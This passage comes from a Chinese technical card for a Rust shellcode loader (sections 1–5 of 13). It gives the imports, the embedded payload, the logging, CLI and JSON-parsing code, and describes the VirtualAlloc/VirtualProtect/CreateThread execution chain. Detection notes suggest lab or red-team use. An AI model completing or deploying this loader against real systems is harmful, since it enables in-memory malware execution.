校验：先执行 `cargo test --release --target x86_64-pc-windows-msvc` 跑第 13 段纯函数离线单元测试（不执行 shellcode、不调 Win32 内存/线程 API），再执行 `.\target\release\rust_sc_loader.exe --selftest 2>verify.jsonl` 并核对 `stdout` 单行 JSON 的 `alloc_executed=false`、`thread_created=false` 与嵌入字节数、退出码 0，以及 `Get-Content verify.jsonl | jq -e -c .` 逐行通过 JSON 校验（`verify.jsonl` 与测试产物用后删除；静态特征核对可用同机 `dumpbin /headers target\release\rust_sc_loader.exe`、`dumpbin /imports target\release\rust_sc_loader.exe` 查看节表与 IAT，本卡未在编写机执行）。

## 代码单元

`src/main.rs` 按职责分为 13 段，每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行。各段按源码顺序拼合（去掉各块首行 `// src/main.rs 第 n/13 段：...` 标注注释）即得完整单文件 `src/main.rs`，配合上方 `Cargo.toml` 可用 `构建：`/`校验：` 命令处理。所有外部依赖只有 `windows` crate 0.58，其余（日志、UTC 时间戳、JSON 解析、十六进制前缀）均用 Rust `std` 实现，便于在离线靶场少拉依赖，并让静态特征干净地归因于 Rust `std` 与目标 Win32 调用链本身。

### 1. 文件头、导入、常量、`include_bytes!` 嵌入与核心类型

本段给出编译目标约束：非 Windows 目标或非 x86_64 目标通过 `#[cfg(...)] compile_error!(...)` 额外给出一条醒目的顶层编译错误提示（rustc 仍会照常报告随后的 windows 导入/链接问题，该提示用于让原因一眼可见）。导入清单涉及的全部 `windows` 模块类型与 `std` 工具，声明嵌入字节静态切片 `EMBEDDED_SC`（默认对应 `<SHELLCODE_BIN>` = `payload/shellcode.bin`）、大小/日志上限常量、`CardError`、`CliOptions`、`Config` 与 `JsonFields`。

```rust
// src/main.rs 第 1/13 段：文件头、导入、常量、include_bytes! 嵌入与核心类型
// R-C2X-188 Rust 版 Shellcode 加载器 —— 仅自有隔离靶场当前进程内执行自备测试载荷。
// 用途：include_bytes! 嵌入只读字节 → VirtualAlloc(RW) → copy_nonoverlapping →
//       VirtualProtect(RX) → 函数指针转换 → CreateThread → WaitForSingleObject →
//       CloseHandle → VirtualFree；--selftest 只读核对，不分配可执行页、不建线程。
// 输入：--config/CSKF_CONFIG（D02 JSON）、--log-level/CSKF_LOG_LEVEL、
//       --shellcode-bin/CSKF_SHELLCODE_BIN（仅作编译期嵌入路径一致性标签）、--wait-ms、--selftest。
// 输出：stderr 上 D02 JSON Lines 日志；--selftest/--help 向 stdout 输出摘要；
//       退出码 0–4 按 D02 第 5.1 节（Rust 自身未捕获 panic 与外部强杀除外）。
// 依赖：windows crate 0.58（特性见 Cargo.toml）、MSVC link.exe、Windows 10/11 x64。
#[cfg(not(windows))]
compile_error!("R-C2X-188 loader targets x86_64-pc-windows-msvc only");
// 非 Windows 目标额外给出明确的顶层编译错误说明（随后 windows 导入错误由编译器照常列出）。
#[cfg(all(windows, not(target_arch = "x86_64")))]
compile_error!("R-C2X-188 loader requires x86_64 target architecture");
// 32 位或其他架构的指针尺寸与 LPTHREAD_START_ROUTINE 约定不同，本卡显式限定 x64 构建。

use std::ffi::c_void;
use std::fmt;
use std::io::Write; // 引入 write!/writeln! 所需的 Write trait；用 lock() 忽略写错误防 panic
use std::sync::atomic::{AtomicU8, Ordering}; // 日志阈值全局原子值，多线程读无数据竞争
use std::time::{Instant, SystemTime, UNIX_EPOCH};

// Win32 API 与常量导入；CloseHandle/HANDLE 在 Foundation，FlushInstructionCache 在 Diagnostics::Debug。
use windows::Win32::Foundation::{CloseHandle, HANDLE};
use windows::Win32::System::Diagnostics::Debug::FlushInstructionCache;
use windows::Win32::System::Memory::{
    VirtualAlloc, VirtualFree, VirtualProtect, MEM_COMMIT, MEM_RELEASE, MEM_RESERVE,
    PAGE_EXECUTE_READ, PAGE_PROTECTION_FLAGS, PAGE_READWRITE,
};
use windows::Win32::System::Threading::{
    CreateThread, GetCurrentProcess, GetExitCodeThread, WaitForSingleObject, INFINITE,
    THREAD_CREATION_FLAGS, WAIT_FAILED, WAIT_OBJECT_0, WAIT_TIMEOUT,
};
// 显式引用 LPTHREAD_START_ROUTINE 类型用于变量标注，核对 CreateThread 第 3 参签名。
use windows::Win32::System::Threading::LPTHREAD_START_ROUTINE;

// <SHELLCODE_BIN> 编译期嵌入点：默认取 Cargo.toml 目录下的 payload/shellcode.bin。
// concat!(env!("CARGO_MANIFEST_DIR"), ...) 展开为字符串字面量，满足 include_bytes! 宏语法；
// 路径相对项目根而非 src/ 目录，避免 include_bytes!("payload/...") 误找 src/payload/... 的坑。
static EMBEDDED_SC: &[u8] =
    include_bytes!(concat!(env!("CARGO_MANIFEST_DIR"), "/payload/shellcode.bin"));

// EMBEDDED_REL_PATH 是与上面嵌入字面量严格对应的相对路径标签（D02 第 4 层默认宏对应值）。
// 若改上方 concat! 里的路径，必须同步改本常量，否则一致性断言会按设计拒绝运行。
const EMBEDDED_REL_PATH: &str = "payload/shellcode.bin";
// D02 第 4 层默认宏对应常量：配置路径、日志级别；文件路径均允许用环境变量/JSON 覆盖。
const DEFAULT_CONFIG_PATH: &str = "./cskf.json";
const DEFAULT_LOG_LEVEL: &str = "INFO";
// MAX_CONFIG_BYTES 对齐 D02 配置文件 1 MiB 上限；MAX_SC_BYTES 对齐 D02 载荷 16 MiB 上限。
const MAX_CONFIG_BYTES: u64 = 1_048_576;
const MAX_SC_BYTES: usize = 16_777_216;
// LOG_COMPONENT 满足 D02 第 4.1 节 component 小写 [a-z0-9_-] 约束，卡内保持一致。
const LOG_COMPONENT: &str = "rust-sc-loader";
// 全局日志阈值：0=DEBUG, 1=INFO, 2=WARN, 3=ERROR；load_config 完成校验后再写入。
static LOG_THRESHOLD: AtomicU8 = AtomicU8::new(1);

/// CardError 是受控错误载体：code 取 D02 退出码 0–4，short 取 E_* 短码，detail 为单行原因。
/// 不在这里打印日志或退出进程，统一交给 main 写 fatal 日志后退出，保证错误路径日志格式一致。
#[derive(Debug, Clone)]
struct CardError {
    code: i32,
    short: &'static str,
    detail: String,
}
impl CardError {
    /// 构造受控错误；detail 接受 &str 或 String，内部统一转为 String 避免悬垂引用。
    fn new(code: i32, short: &'static str, detail: impl Into<String>) -> Self {
        Self { code, short, detail: detail.into() }
    }
}
impl fmt::Display for CardError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "{}: {}", self.short, self.detail)
    }
}
impl std::error::Error for CardError {}

/// CliOptions 保存命令行解析结果；Option 字段为 None 表示该层未提供，交由下层补齐。
/// wait_ms=0 约定为 INFINITE；help/selftest 为布尔开关；explicit_config 标记 --config 显式给出。
#[derive(Debug, Default, Clone)]
struct CliOptions {
    config_path: Option<String>,
    log_level: Option<String>,
    shellcode_bin: Option<String>,
    explicit_config: bool,
    selftest: bool,
    help: bool,
    wait_ms: u32,
}
/// Config 是四层合并并校验后的运行配置，只保留后续主流程真正读取的三个字段。
struct Config {
    log_level: String,
    shellcode_bin: String,
    wait_ms: u32,
}
/// JsonFields 保存 JSON 解析器提取出的本卡字段与统计信息，字段值已确保是字符串类型。
#[derive(Debug, Default)]
struct JsonFields {
    log_level: Option<String>,
    shellcode_bin: Option<String>,
    unknown_keys: usize,
}
```
条件：见卡头前提；编译目标须为 `x86_64-pc-windows-msvc` 且存在 `<CARGO_MANIFEST_DIR>/payload/shellcode.bin`（否则 `include_bytes!` 在编译期报 `couldn't read`）；`Cargo.toml` 已启用第 1 段 `use` 涉及的 5 个 `windows` 特性。
检测/噪声：本段仅做编译期声明与 `include_bytes!` 静态嵌入，运行前嵌入字节已在 EXE 的 `.rdata` 只读节内（静态扫描可直接看到明文测试桩或自备载荷字节）；不产生运行时文件、进程或内存分配事件。

### 2. JSON Lines 日志、UTC 时间戳、JSON 转义与脱敏 hex 前缀

本段实现 D02 第 4 节的 `stderr` JSON Lines 输出：`log_level_num`/`level_name` 映射级别，`json_escape` 按字符转义防止多字节 UTF-8 被按字节拆坏，`civil_from_days` 与 `utc_now` 用纯 `std` 把系统时钟换算成带 `Z` 的 UTC 毫秒时间戳（避免引入 `chrono` 额外依赖），`emit_log` 按 `LOG_THRESHOLD` 过滤并写出固定字段与按需可选字段，`hex_prefix` 提供 D02 第 4.3 节允许的前 16 字节十六进制脱敏核对值。

```rust
// src/main.rs 第 2/13 段：JSON Lines 日志、UTC 时间戳、JSON 转义与脱敏 hex 前缀
/// log_level_num：把 D02 枚举字符串映射为阈值 0..3；非法字符串返回 None，由调用方归 E_ARG(1)。
fn log_level_num(s: &str) -> Option<u8> {
    // 严格匹配大写四值，不接受大小写混合，保证配置校验口径确定
    match s { "DEBUG" => Some(0), "INFO" => Some(1), "WARN" => Some(2), "ERROR" => Some(3), _ => None }
}
/// level_name：把阈值 0..3 转回 D02 级别名；未知数值兜底为 ERROR，供 emit_log 输出使用。
fn level_name(n: u8) -> &'static str {
    match n { 0 => "DEBUG", 1 => "INFO", 2 => "WARN", _ => "ERROR" }
}
/// json_escape：输出不含外层引号的 JSON 字符串内容；按 Unicode 标量逐字符处理，保留原 UTF-8 文本。
/// 控制字符转义为 \n/\r/\t 或 \u00XX，确保 msg/err 不会引入未转义换行破坏单行 JSONL。
fn json_escape(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 8);
    for ch in s.chars() {
        match ch {
            '"' => out.push_str("\\\""), '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"), '\r' => out.push_str("\\r"), '\t' => out.push_str("\\t"),
            c if (c as u32) < 0x20 => {
                // 其余 C0 控制字符统一 \u00XX；format! 只产生 ASCII 字符，不影响原多字节字符
                out.push_str(&format!("\\u{:04x}", c as u32));
            }
            c => out.push(c),
        }
    }
    out
}
/// civil_from_days：Howard Hinnant 公历换算算法，输入距 1970-01-01 的天数，输出 (年, 月, 日)。
/// 纯整数运算无系统时区依赖，配合 UTC 秒数保证日志时间戳固定为 UTC 而非本地时区。
fn civil_from_days(days: i64) -> (i64, i64, i64) {
    // 平移到 0000-03-01 纪年起点，使闰日落在周期末尾；era 处理负天数的向下整除
    let z = days + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = z - era * 146_097; // 纪元内第几天 [0, 146096]
    let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365; // 纪元内第几年 [0, 399]
    let y = yoe + era * 400; // 推算基准年（对应 3 月开始的年）
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100); // 该年 3 月 1 日起算的第几天
    let mp = (5 * doy + 2) / 153; // 以 3 月为 0 的月份序号 [0, 11]
    let d = doy - (153 * mp + 2) / 5 + 1; // 日 [1, 31]
    let m = if mp < 10 { mp + 3 } else { mp - 9 }; // 还原为 1–12 月
    if m <= 2 { (y + 1, m, d) } else { (y, m, d) } // 1、2 月属于下一年公历年
}
/// utc_now：生成 RFC 3339 UTC 毫秒时间戳 YYYY-MM-DDTHH:MM:SS.mmmZ；系统时钟早于 epoch 时回退 0 时刻。
fn utc_now() -> String {
    // duration_since 在系统时间异常早于 1970 时返回 Err，unwrap_or(0) 兜底而不 panic
    let total_ms = SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_millis() as i64).unwrap_or(0);
    // 用欧几里得除法拆分毫秒与当天秒数，保证毫秒余数与秒余数恒非负
    let secs = total_ms.div_euclid(1000);
    let millis = total_ms.rem_euclid(1000);
    let days = secs.div_euclid(86_400);
    let sod = secs.rem_euclid(86_400);
    let (y, m, d) = civil_from_days(days);
    format!("{:04}-{:02}-{:02}T{:02}:{:02}:{:02}.{:03}Z", y, m, d, sod / 3600, (sod % 3600) / 60, sod % 60, millis)
}
/// emit_log：按 D02 第 4.1 节向 stderr 写一条 JSON Lines。
/// 输入级别数值 lvl、事件名、结果码 rc、消息与可选 err/bytes/duration_ms；无返回值。
/// 失败分支：低于 LOG_THRESHOLD 直接丢弃；msg/err 按字符截断到 256；stderr 写失败忽略，绝不 panic 或改退出码。
fn emit_log(lvl: u8, event: &str, rc: i32, msg: &str, err: Option<&str>, bytes: Option<usize>, dur_ms: Option<u128>) {
    if lvl < LOG_THRESHOLD.load(Ordering::Relaxed) { return; } // 阈值过滤在格式化之前，省开销
    // chars().take(256) 按 Unicode 字符截断，不会像 s[..256] 那样切在多字节字符中间 panic
    let msg_cut: String = msg.chars().take(256).collect();
    // 固定字段每行必出；session_id/task_id 无会话上下文恒为空串；字面量大括号用 {{ }} 转义
    let mut line = format!(
        "{{\"ts\":\"{}\",\"level\":\"{}\",\"component\":\"{}\",\"event\":\"{}\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":{},\"msg\":\"{}\"",
        utc_now(), level_name(lvl), LOG_COMPONENT, json_escape(event), rc, json_escape(&msg_cut)
    );
    if let Some(e) = err {
        // 可选 err 不适用时省略，不写 null 占位（D02 4.1）
        let e_cut: String = e.chars().take(256).collect();
        line.push_str(&format!(",\"err\":\"{}\"", json_escape(&e_cut)));
    }
    if let Some(b) = bytes { line.push_str(&format!(",\"bytes\":{}", b)); }
    if let Some(d) = dur_ms { line.push_str(&format!(",\"duration_ms\":{}", d)); }
    line.push('}');
    // lock 句柄后一次 writeln! 写出整行加 \n；let _ = 忽略 Result，管道关闭不会触发 eprintln! 式 panic
    let stderr = std::io::stderr();
    let mut guard = stderr.lock();
    let _ = writeln!(guard, "{}", line);
}
/// hex_prefix：取输入前 max_n 字节（不足按实际长度）转小写十六进制，用于 D02 4.3 允许的脱敏核对。
fn hex_prefix(data: &[u8], max_n: usize) -> String {
    let n = data.len().min(max_n); // 防越界，空输入自然返回空串
    let mut s = String::with_capacity(n * 2);
    for b in &data[..n] { s.push_str(&format!("{:02x}", b)); }
    s
}
```
条件：见卡头前提；`emit_log` 依赖可写的 `stderr`（写失败静默忽略），`utc_now` 依赖系统时钟可读（异常时回退 Unix 纪元时间戳，不影响主流程退出码）。
检测/噪声：日志只写到 `stderr`（本程序自产记录，非系统遥测），重定向到文件时的文件创建由调用方 shell 完成（Sysmon 11 视调用方而定）；不打印内存绝对地址、配置原文或载荷完整字节。

### 3. 命令行参数解析、数值校验与用法输出

本段实现命令行专有参数解析：`next_val` 统一取下一参数并拒绝缺值或空串，`parse_u32_dec` 只接受纯十进制数字且防 `u32` 溢出，`parse_args` 按序扫描 `--config`、`--log-level`、`--shellcode-bin`、`--wait-ms`、`--selftest`、`--help`。未知参数、缺值或数值越界均返回 `CardError(1, "E_ARG", ...)`；`--help` 只置标记位，由 `run` 直接打印帮助后退出 0，不进入配置读取。

```rust
// src/main.rs 第 3/13 段：命令行参数解析、数值校验与用法输出
/// next_val：从参数迭代器取当前选项的值；缺值或空串都判 E_ARG(1)，避免把空路径/空级别静默传下去。
fn next_val<I: Iterator<Item = String>>(it: &mut I, name: &str) -> Result<String, CardError> {
    let v = it.next().ok_or_else(|| CardError::new(1, "E_ARG", format!("{name} requires a value")))?;
    if v.is_empty() { return Err(CardError::new(1, "E_ARG", format!("{name} value must not be empty"))); }
    Ok(v) // 通过所有权返回 String，不借用迭代器内部缓冲，后续可继续 next()
}
/// parse_u32_dec：严格十进制 u32 解析；拒绝前导 + 号、空白与超 u32::MAX 溢出值，成功返回 Some(n)。
fn parse_u32_dec(s: &str) -> Option<u32> {
    // u32::from_str 会接受 "+12"，先限定全部字符为 ASCII 数字把语法收紧
    if s.is_empty() || !s.bytes().all(|b| b.is_ascii_digit()) { return None; }
    s.parse::<u32>().ok() // 溢出时 from_str 返回 Err，转为 None
}
/// check_short_text：校验路径/标签类字符串长度 ≤260 字符且不含 NUL，供命令行层先做一次快速拒绝。
fn check_short_text(s: &str, label: &str) -> Result<(), CardError> {
    if s.chars().count() > 260 || s.contains('\0') {
        return Err(CardError::new(1, "E_ARG", format!("{label} exceeds 260 chars or contains NUL")));
    }
    Ok(())
}
/// usage：向 stdout 打印本卡命令行与配置优先级说明；只写 stdout，不读配置、不调用任何 Win32 API。
fn usage() {
    // 示例只使用本机路径与公开无害测试桩参数说明，不含真实地址、令牌或外部服务
    println!(
        "Rust shellcode loader (R-C2X-188, isolated lab process only)\n\
         Priority: CLI > CSKF_* env > JSON field > default constant\n\
         --config <file>         JSON config path (default ./cskf.json)\n\
         --log-level <LEVEL>     DEBUG|INFO|WARN|ERROR (default INFO)\n\
         --shellcode-bin <path>  must match compile-time embedded label (default payload/shellcode.bin)\n\
         --wait-ms <0..600000>   0 = INFINITE (default, WaitForSingleObject(h, INFINITE))\n\
         --selftest              read-only config/embedded-byte check; no VirtualAlloc/CreateThread\n\
         --help                  print this help and exit 0"
    );
}
/// parse_args：解析 -- 开头的长选项，返回 CliOptions；未知参数、缺值、数值越界或超长路径返回 E_ARG(1)。
/// 重复给出同一选项时后值覆盖前值；--wait-ms 限定 0..=600000（0 代表 INFINITE）。
fn parse_args<I: Iterator<Item = String>>(args: I) -> Result<CliOptions, CardError> {
    let mut it = args;
    let mut o = CliOptions::default();
    while let Some(a) = it.next() {
        match a.as_str() {
            "--help" => o.help = true, // 不在解析中途退出，允许统一由 run 处理返回 Ok
            "--selftest" => o.selftest = true,
            "--config" => {
                let v = next_val(&mut it, "--config")?;
                check_short_text(&v, "--config")?;
                o.explicit_config = true; // 显式 --config 不存在时文件层必须报错而非回退默认值
                o.config_path = Some(v);
            }
            "--log-level" => o.log_level = Some(next_val(&mut it, "--log-level")?),
            "--shellcode-bin" => {
                let v = next_val(&mut it, "--shellcode-bin")?;
                check_short_text(&v, "--shellcode-bin")?;
                o.shellcode_bin = Some(v);
            }
            "--wait-ms" => {
                let raw = next_val(&mut it, "--wait-ms")?;
                // 0..=600000（10 分钟）上限防止误传超大毫秒数导致观测进程长期挂起
                let ms = parse_u32_dec(&raw).filter(|m| *m <= 600_000)
                    .ok_or_else(|| CardError::new(1, "E_ARG", "--wait-ms must be decimal 0..=600000"))?;
                o.wait_ms = ms;
            }
            other => return Err(CardError::new(1, "E_ARG", format!("unknown argument: {other}"))),
        }
    }
    Ok(o)
}
```
条件：见卡头前提；`parse_args` 只消费传入的字符串迭代器（正式由 `run` 传 `std::env::args().skip(1)`），不读文件、不读环境变量；本段函数可被单元测试直接调用。
检测/噪声：命令行内容在进程启动时已由 Windows 传给进程，运行本卡 EXE（含 `--selftest` 等参数）会产生 Sysmon 1（`ProcessCreate`）或安全日志 4688 的 `CommandLine` 记录；参数错误只写 `fatal` JSONL 到 `stderr` 并返回退出码 1。

### 4. JSON 解析器（上）：游标、字符串转义与 Unicode 代理对

本段定义字节游标解析器 `JsonParser` 与字符串/基础词法方法。使用 `&[u8]` 字节游标而非 `&str` 按索引切片，是为了彻底避开在 UTF-8 多字节序列中间切字符串导致的 Rust panic；字符串普通字节原样压入 `Vec<u8>`，`\uXXXX` 解码后经 `char::from_u32` 与 UTF-16 代理对合成再编码为 UTF-8，最后 `String::from_utf8` 收口。所有语法错误统一返回 `Err(())`，由上层第 6 段映射为 `E_JSON`（退出 3）。

```rust
// src/main.rs 第 4/13 段：JSON 解析器（上）：游标、字符串转义与 Unicode 代理对
/// JsonParser 是单遍严格 JSON 校验器状态；src 为已验证合法 UTF-8 的配置字节切片。
/// depth 防深嵌套耗尽栈；log_level/shellcode_bin 收集顶层字符串字段；type_error 记录首个非字符串字段名。
struct JsonParser<'a> {
    src: &'a [u8],
    pos: usize,
    depth: usize,
    log_level: Option<String>,
    shellcode_bin: Option<String>,
    type_error: Option<String>,
    unknown_keys: usize,
}
impl<'a> JsonParser<'a> {
    /// new：以配置文本构造解析器，游标与深度归零，提取槽位清空。
    fn new(text: &'a str) -> Self {
        Self {
            src: text.as_bytes(), pos: 0, depth: 0,
            log_level: None, shellcode_bin: None, type_error: None, unknown_keys: 0,
        }
    }
    /// ws：跳过 RFC 8259 允许的四种空白字节（空格、\t、\r、\n），其余字符一律不跳。
    fn ws(&mut self) {
        while self.pos < self.src.len() {
            match self.src[self.pos] {
                b' ' | b'\t' | b'\r' | b'\n' => self.pos += 1, // 每跳一个 ASCII 空白前进一步
                _ => break,
            }
        }
    }
    /// hex4：读取 \u 后 4 位十六进制码元；不足 4 位或含非十六进制字符返回 Err(())。
    fn hex4(&mut self) -> Result<u32, ()> {
        if self.pos + 4 > self.src.len() { return Err(()); } // 边界预检防越界
        let mut v: u32 = 0;
        for _ in 0..4 {
            // 把 ASCII 十六进制字符折算成 0–15；非法字符直接失败
            let d = match self.src[self.pos] {
                b'0'..=b'9' => (self.src[self.pos] - b'0') as u32,
                b'a'..=b'f' => (self.src[self.pos] - b'a' + 10) as u32,
                b'A'..=b'F' => (self.src[self.pos] - b'A' + 10) as u32,
                _ => return Err(()),
            };
            self.pos += 1;
            v = (v << 4) | d; // 左移 4 位拼入下一个半字节
        }
        Ok(v)
    }
    /// push_cp：把 Unicode 标量编码为 UTF-8 追加到 out；拒绝代理区码点与超 U+10FFFF 值。
    fn push_cp(out: &mut Vec<u8>, cp: u32) -> Result<(), ()> {
        // char::from_u32 对 D800..DFFF 代理区与 >10FFFF 返回 None，统一按语法非法拒绝
        let ch = char::from_u32(cp).ok_or(())?;
        let mut buf = [0u8; 4];
        out.extend_from_slice(ch.encode_utf8(&mut buf).as_bytes());
        Ok(())
    }
    /// string：解析带双引号的 JSON 字符串，解码全部转义并返回 Rust String；未闭合或非法转义返回 Err(())。
    /// 不变量：输入 &str 已整体通过 UTF-8 校验，而 '"' 与 '\\' 均为 ASCII（不会出现在多字节序列内部），
    /// 因此按字节推进后再用 String::from_utf8 收口不会产生撕裂的多字节序列。
    fn string(&mut self) -> Result<String, ()> {
        if self.pos >= self.src.len() || self.src[self.pos] != b'"' { return Err(()); }
        self.pos += 1; // 消费起始双引号
        let mut out: Vec<u8> = Vec::new();
        while self.pos < self.src.len() {
            let b = self.src[self.pos]; // u8 为 Copy，不持有 self 借用，后续可自由改 self.pos
            self.pos += 1;
            if b == b'"' { return String::from_utf8(out).map_err(|_| ()); } // 闭合引号完成
            if b < 0x20 { return Err(()); } // RFC 8259 禁止未转义的原始控制字符
            if b != b'\\' { out.push(b); continue; } // 普通字节（含 UTF-8 续字节）原样保留
            if self.pos >= self.src.len() { return Err(()); } // 末尾孤立反斜杠非法
            let esc = self.src[self.pos];
            self.pos += 1;
            match esc {
                b'"' => out.push(b'"'), b'\\' => out.push(b'\\'), b'/' => out.push(b'/'),
                b'b' => out.push(0x08), b'f' => out.push(0x0C), b'n' => out.push(b'\n'),
                b'r' => out.push(b'\r'), b't' => out.push(b'\t'),
                b'u' => {
                    let hi = self.hex4()?; // 读高 16 位码元
                    let cp = if (0xD800..=0xDBFF).contains(&hi) {
                        // 高代理后必须紧跟 \uXXXX 形式的低代理，否则视为孤立代理拒绝
                        if self.pos + 2 > self.src.len() || self.src[self.pos] != b'\\' || self.src[self.pos + 1] != b'u' {
                            return Err(());
                        }
                        self.pos += 2;
                        let lo = self.hex4()?;
                        if !(0xDC00..=0xDFFF).contains(&lo) { return Err(()); }
                        // UTF-16 代理对合成公式：0x10000 + (高-0xD800)*0x400 + (低-0xDC00)
                        0x10000 + ((hi - 0xD800) << 10) + (lo - 0xDC00)
                    } else if (0xDC00..=0xDFFF).contains(&hi) { return Err(()); } else { hi }; // 孤立低代理拒绝
                    Self::push_cp(&mut out, cp)?;
                }
                _ => return Err(()), // \x、\0、单引号等均非 JSON 合法转义
            }
        }
        Err(()) // 到达文件尾仍未见闭合双引号
    }
```
条件：见卡头前提；本段为纯内存切片解析，输入须已通过第 6 段的 UTF-8 与 1 MiB 大小门禁；任何解析失败返回 `Err(())` 后解析器不再复用。
检测/噪声：纯 CPU 内存操作，无文件、网络、注册表或进程副作用；因不调用 `unwrap()`/`expect()` 或越界索引，不会主动触发 Rust panic 运行时打印路径。

### 5. JSON 解析器（中）：数值、字面量与递归值/对象/数组分支

本段继续在第二个 `impl<'a> JsonParser<'a>` 块中实现 `skip_lit`、严格 RFC 8259 数值 `number`、对象体 `object_body`、数组体 `array_body` 与递归入口 `value`。对象分支在本地 `seen` 表检测重复键（命中即判 `E_JSON`），顶层 `top=true` 时只把 `log_level` 和 `shellcode_bin` 的非字符串值记入 `type_error`（值本身仍完整做语法解析），其余顶层键只累计 `unknown_keys` 个数，绝不记录或输出键值内容。

```rust
// src/main.rs 第 5/13 段：JSON 解析器（中）：数值、字面量与递归值/对象/数组分支
impl<'a> JsonParser<'a> {
    /// skip_lit：匹配 true/false/null 字面量并前移游标；不完整或拼写不符返回 Err(())。
    fn skip_lit(&mut self, lit: &[u8]) -> Result<(), ()> {
        // 先查长度再逐字节比对，避免 slice 越界；成功一次性推进固定长度
        if self.pos + lit.len() > self.src.len() { return Err(()); }
        if &self.src[self.pos..self.pos + lit.len()] != lit { return Err(()); }
        self.pos += lit.len();
        Ok(())
    }
    /// number：按 RFC 8259 校验可选负号、整数（禁前导零）、小数与指数语法；不转浮点，只验词法。
    /// NaN/Infinity 不以数字分支进入，且首字符不在 value 的匹配集合内，自然被拒绝。
    fn number(&mut self) -> Result<(), ()> {
        if self.pos < self.src.len() && self.src[self.pos] == b'-' { self.pos += 1; } // 可选负号
        if self.pos >= self.src.len() { return Err(()); } // 只有负号没有数字非法
        if self.src[self.pos] == b'0' {
            self.pos += 1;
            // 0 后紧跟数字属于前导零（如 012），按 E_JSON 拒绝
            if self.pos < self.src.len() && self.src[self.pos].is_ascii_digit() { return Err(()); }
        } else if self.src[self.pos].is_ascii_digit() {
            while self.pos < self.src.len() && self.src[self.pos].is_ascii_digit() { self.pos += 1; }
        } else { return Err(()); }
        if self.pos < self.src.len() && self.src[self.pos] == b'.' {
            self.pos += 1;
            // 小数点后必须至少一位数字，1. 与 1.e2 均非法
            if self.pos >= self.src.len() || !self.src[self.pos].is_ascii_digit() { return Err(()); }
            while self.pos < self.src.len() && self.src[self.pos].is_ascii_digit() { self.pos += 1; }
        }
        if self.pos < self.src.len() && (self.src[self.pos] == b'e' || self.src[self.pos] == b'E') {
            self.pos += 1;
            if self.pos < self.src.len() && (self.src[self.pos] == b'+' || self.src[self.pos] == b'-') { self.pos += 1; }
            // 指数符号后同样必须至少一位数字，1e+ 非法
            if self.pos >= self.src.len() || !self.src[self.pos].is_ascii_digit() { return Err(()); }
            while self.pos < self.src.len() && self.src[self.pos].is_ascii_digit() { self.pos += 1; }
        }
        Ok(())
    }
    /// object_body：解析当前游标处的对象（首字节为 '{'）；重复键、缺冒号或缺逗号返回 Err(())。
    fn object_body(&mut self, top: bool) -> Result<(), ()> {
        self.pos += 1; // 消费 '{'
        self.ws();
        let mut seen: Vec<String> = Vec::new(); // 当前对象作用域的已见键集合，嵌套对象各自独立
        if self.pos < self.src.len() && self.src[self.pos] == b'}' {
            self.pos += 1; return Ok(()); // 空对象 {} 直接合法结束
        }
        loop {
            self.ws();
            let key = self.string()?; // 键必须是双引号字符串
            // 同一对象内重复键拒绝（D02/Ekko 同口径，避免后值悄悄覆盖前值）
            if seen.iter().any(|k| k == &key) { return Err(()); }
            seen.push(key.clone());
            self.ws();
            if self.pos >= self.src.len() || self.src[self.pos] != b':' { return Err(()); }
            self.pos += 1;
            self.ws();
            if top && (key == "log_level" || key == "shellcode_bin") {
                if self.pos < self.src.len() && self.src[self.pos] == b'"' {
                    // 字符串类型：解码后存入对应字段槽位
                    let val = self.string()?;
                    if key == "log_level" { self.log_level = Some(val); } else { self.shellcode_bin = Some(val); }
                } else {
                    // 非字符串值：先记字段名（仅固定两个内部字段名）并完整解析其语法，最后统一归 E_VERIFY
                    if self.type_error.is_none() { self.type_error = Some(key); }
                    self.value(false)?;
                }
            } else {
                if top { self.unknown_keys += 1; } // 只累计个数，不保存未知键名也不保存值
                self.value(false)?;
            }
            self.ws();
            if self.pos >= self.src.len() { return Err(()); }
            let sep = self.src[self.pos];
            self.pos += 1;
            if sep == b'}' { break; } // 正常闭合对象
            if sep != b',' { return Err(()); } // 既不是 } 也不是 , 说明缺分隔符或尾随逗号
            // 若逗号后紧跟 }，下一轮 string() 会因遇 } 而非 " 返回 Err，自然拒绝尾随逗号
        }
        Ok(())
    }
    /// array_body：解析当前游标处的数组（首字节为 '['）；本卡字段均为标量，数组只做纯语法校验。
    fn array_body(&mut self) -> Result<(), ()> {
        self.pos += 1; // 消费 '['
        self.ws();
        if self.pos < self.src.len() && self.src[self.pos] == b']' {
            self.pos += 1; return Ok(()); // 空数组 [] 合法
        }
        loop {
            self.value(false)?; // 数组内 top=false，不污染顶层提取槽位
            self.ws();
            if self.pos >= self.src.len() { return Err(()); }
            let sep = self.src[self.pos];
            self.pos += 1;
            if sep == b']' { break; }
            if sep != b',' { return Err(()); }
        }
        Ok(())
    }
    /// value：按首字节分派值解析；统一在进入时加深度计数、返回前减回，失败立即中断整份解析。
    fn value(&mut self, top: bool) -> Result<(), ()> {
        self.ws();
        if self.pos >= self.src.len() { return Err(()); } // 冒号后或数组元素位置缺值
        self.depth += 1;
        if self.depth > 64 { return Err(()); } // 超过 64 层拒绝，防恶意嵌套耗尽主线程栈
        let c = self.src[self.pos];
        let res = match c {
            b'{' => self.object_body(top),
            b'[' => self.array_body(),
            b'"' => self.string().map(|_| ()), // 非提取字符串只需语法通过，丢弃已分配内容
            b't' => self.skip_lit(b"true"),
            b'f' => self.skip_lit(b"false"),
            b'n' => self.skip_lit(b"null"),
            b'-' | b'0'..=b'9' => self.number(),
            _ => Err(()),
        };
        self.depth -= 1;
        res
    }
}
```
条件：见卡头前提；本段纯内存递归校验，依赖输入字节为合法 UTF-8 且长度 ≤1 MiB（由第 6 段保证），嵌套上限 64 层与对象/数组递归调用共同受 `depth` 约束。
检测/噪声：无独立系统行为，随主流程配置加载触发；对畸形 JSON（重复键、`NaN`、尾随逗号等）在纯内存阶段即返回 `Err(())`，不触碰任何 Win32 API。

### 6. JSON 解析器（下）：顶层 `parse`、字段提取与配置文件读取门禁

